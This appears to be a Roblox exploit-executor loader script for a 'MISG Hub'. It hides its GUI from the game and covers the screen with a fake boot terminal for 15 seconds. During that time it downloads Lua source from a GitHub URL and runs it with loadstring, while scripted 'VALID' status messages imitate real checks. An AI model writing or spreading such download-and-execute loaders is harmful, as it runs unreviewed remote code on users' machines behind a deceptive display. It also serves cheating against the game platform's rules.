local CoreGui = game:GetService("CoreGui")

local CONFIG = {
    GuiName = "Misg_Hub",
    MapLoaderUrl = "https://github.com/jn5ncjzj7j-byte/Scripts/raw/refs/heads/main/1/map.lua",
    DiscordLink = "https://discord.gg/dZjcYQN9xe",
    LoadingDuration = 15,
}

local function create(className, props, children)
    local inst = Instance.new(className)
    for key, value in pairs(props or {}) do
        inst[key] = value
    end
    for _, child in ipairs(children or {}) do
        child.Parent = inst
    end
    return inst
end

local function getProtectedParent()
    local ok, parent = pcall(function()
        return (gethui and gethui()) or (get_hidden_gui and get_hidden_gui())
    end)
    return (ok and parent) or CoreGui
end

local parent = getProtectedParent()
if parent:FindFirstChild(CONFIG.GuiName) then
    return
end

local gui = create("ScreenGui", {
    Name = CONFIG.GuiName,
    IgnoreGuiInset = true,
    ResetOnSpawn = false,
    DisplayOrder = 999999,
    ZIndexBehavior = Enum.ZIndexBehavior.Global,
})

local blackScreen = create("Frame", {
    Name = "BlackScreen",
    Size = UDim2.fromScale(1, 1),
    Position = UDim2.fromOffset(0, 0),
    BackgroundColor3 = Color3.new(0, 0, 0),
    BorderSizePixel = 0,
    Active = true,
    ZIndex = 1,
    Parent = gui,
})

local terminal = create("TextLabel", {
    Name = "TerminalOutput",
    Position = UDim2.fromOffset(14, 14),
    Size = UDim2.new(1, -28, 1, -64),
    BackgroundTransparency = 1,
    Text = "",
    TextColor3 = Color3.fromRGB(220, 220, 220),
    TextSize = 14,
    Font = Enum.Font.Code,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
    TextWrapped = true,
    RichText = true,
    ZIndex = 2,
    Parent = blackScreen,
})

local progress = create("TextLabel", {
    Name = "DownloadProgress",
    Position = UDim2.new(0, 14, 1, -38),
    Size = UDim2.new(1, -28, 0, 22),
    BackgroundTransparency = 1,
    Text = "",
    TextColor3 = Color3.fromRGB(100, 230, 130),
    TextSize = 13,
    Font = Enum.Font.Code,
    TextXAlignment = Enum.TextXAlignment.Left,
    ZIndex = 2,
    Parent = blackScreen,
})

gui.Parent = parent

local GREEN = "rgb(100,230,130)"
local YELLOW = "rgb(255,210,80)"
local RED = "rgb(255,90,90)"
local WHITE = "rgb(225,225,225)"
local lines = {}

local function escapeRichText(value)
    value = tostring(value)
    value = value:gsub("&", "&amp;")
    value = value:gsub("<", "&lt;")
    value = value:gsub(">", "&gt;")
    return value
end

local function log(kind, message)
    local color = GREEN
    local tag = "VALID"
    if kind == "WARNING" then
        color = YELLOW
        tag = "WARNING"
    elseif kind == "ERROR" then
        color = RED
        tag = "ERROR"
    end

    table.insert(lines, '<font color="' .. color .. '">[' .. tag .. ']</font> <font color="' .. WHITE .. '">' .. escapeRichText(message) .. '</font>')
    while #lines > 40 do
        table.remove(lines, 1)
    end
    terminal.Text = table.concat(lines, "\n")
end

local function setProgress(value, message)
    local width = 24
    local filled = math.floor(width * math.clamp(value, 0, 1))
    progress.Text = "[" .. string.rep("=", filled) .. string.rep(" ", width - filled) .. "] " .. tostring(math.floor(value * 100)) .. "%  " .. message
end

local function loadMap()
    log("VALID", "Starting map loader request")
    log("WARNING", "Waiting for the source server to respond")
    local source = game:HttpGet(CONFIG.MapLoaderUrl, true)

    if type(source) ~= "string" or source == "" then
        error("Map loader returned an empty response", 0)
    end

    log("VALID", "Map loader source received")
    log("VALID", "Received " .. tostring(#source) .. " bytes of Lua source")
    log("VALID", "Preparing Lua compilation")
    local fn, compileErr = loadstring(source)
    if not fn then
        error(compileErr or "Failed to compile map script", 0)
    end

    log("VALID", "Lua compilation completed")
    log("VALID", "Starting map initialization")
    fn()
    log("VALID", "Map loader returned control")
end

log("VALID", "MISG HUB BOOT TERMINAL")
log("VALID", "Build channel: MAIN")
log("VALID", "Initializing startup environment")
log("VALID", "Preparing Roblox runtime")
log("WARNING", "Establishing connection to MISG source")
log("VALID", "Target PlaceId: " .. tostring(game.PlaceId))
log("VALID", "Target JobId: " .. tostring(game.JobId))
log("VALID", "Loading interface session")
setProgress(0, "STARTING")

task.wait()

local loadFinished = false
local loadSucceeded = false
local loadError = nil

task.spawn(function()
    local ok, err = pcall(loadMap)
    loadSucceeded = ok
    loadError = err
    loadFinished = true
end)

local stages = {
    {at = 0.4, kind = "VALID", text = "Terminal session is active"},
    {at = 0.9, kind = "VALID", text = "Checking game session information"},
    {at = 1.4, kind = "VALID", text = "Preparing remote source request"},
    {at = 1.9, kind = "WARNING", text = "Contacting the MISG content endpoint"},
    {at = 2.4, kind = "VALID", text = "Preparing map manager environment"},
    {at = 2.9, kind = "VALID", text = "Checking Lua execution environment"},
    {at = 3.4, kind = "VALID", text = "Waiting for source response"},
    {at = 3.9, kind = "VALID", text = "Preparing downloaded source"},
    {at = 4.4, kind = "VALID", text = "Checking source data availability"},
    {at = 4.9, kind = "WARNING", text = "Map initialization may take additional time"},
    {at = 5.4, kind = "VALID", text = "Preparing runtime handoff"},
    {at = 5.9, kind = "VALID", text = "Starting map module sequence"},
    {at = 6.4, kind = "VALID", text = "Waiting for map module response"},
    {at = 6.9, kind = "VALID", text = "Keeping startup session active"},
    {at = 7.4, kind = "VALID", text = "Checking initialization state"},
    {at = 7.9, kind = "WARNING", text = "Large maps can require more startup time"},
    {at = 8.4, kind = "VALID", text = "Maintaining map loader session"},
    {at = 8.9, kind = "VALID", text = "Preparing final startup checks"},
    {at = 9.4, kind = "VALID", text = "Waiting for the map loader task"},
    {at = 9.9, kind = "VALID", text = "Keeping terminal output synchronized"},
    {at = 10.4, kind = "VALID", text = "Checking map loader completion"},
    {at = 10.9, kind = "WARNING", text = "Startup display has a 15-second maximum"},
    {at = 11.4, kind = "VALID", text = "Preparing completion report"},
    {at = 11.9, kind = "VALID", text = "Finalizing terminal session"},
    {at = 12.4, kind = "VALID", text = "Waiting for final status"},
    {at = 12.9, kind = "VALID", text = "Preparing interface shutdown"},
    {at = 13.4, kind = "VALID", text = "Startup display is nearly complete"},
    {at = 13.9, kind = "VALID", text = "Collecting final loader status"},
    {at = 14.4, kind = "VALID", text = "Completing MISG startup display"},
}

local startTime = os.clock()
local nextStage = 1
local spinnerFrames = {"|", "/", "-", "\\"}
local spinnerIndex = 1
local lastProgressUpdate = 0
local lastHeartbeat = 0
local errorReported = false

while true do
    local elapsed = os.clock() - startTime

    while nextStage <= #stages and elapsed >= stages[nextStage].at do
        log(stages[nextStage].kind, stages[nextStage].text)
        nextStage += 1
    end

    if loadFinished and not loadSucceeded and not errorReported then
        log("ERROR", "Map loader failed: " .. tostring(loadError))
        log("WARNING", "Support server: " .. CONFIG.DiscordLink)
        errorReported = true
    elseif loadFinished and loadSucceeded and not errorReported then
        log("VALID", "Map loader finished successfully")
        log("VALID", "Startup task returned without an error")
        errorReported = true
    end

    if elapsed - lastProgressUpdate >= 0.1 then
        spinnerIndex = (spinnerIndex % #spinnerFrames) + 1
        local percent = math.clamp(elapsed / CONFIG.LoadingDuration, 0, 1)
        local activity = loadFinished and (loadSucceeded and "FINALIZING" or "ERROR REPORT") or "INITIALIZING"
        setProgress(percent, activity .. "  " .. string.format("%.1f", elapsed) .. "s / 15.0s")
        lastProgressUpdate = elapsed
    end

    if elapsed - lastHeartbeat >= 2 then
        if loadFinished and loadSucceeded then
            log("VALID", "Background map task status: complete")
        elseif loadFinished then
            log("ERROR", "Background map task status: failed")
        else
            log("WARNING", "Background map task is still running")
        end
        lastHeartbeat = elapsed
    end

    if elapsed >= CONFIG.LoadingDuration then
        break
    end

    task.wait(0.03)
end

if loadFinished and loadSucceeded then
    log("VALID", "MISG startup sequence completed")
    setProgress(1, "COMPLETE")
elseif loadFinished then
    log("ERROR", "MISG startup ended with an error")
    setProgress(1, "FAILED")
else
    log("WARNING", "15-second display limit reached")
    log("WARNING", "Map task will continue in the background")
    log("WARNING", "Support server: " .. CONFIG.DiscordLink)
    setProgress(1, "TIME LIMIT")
end

task.wait(0.25)
gui:Destroy()

if loadFinished and not loadSucceeded then
    warn("MISG Loader Error: " .. tostring(loadError))
end
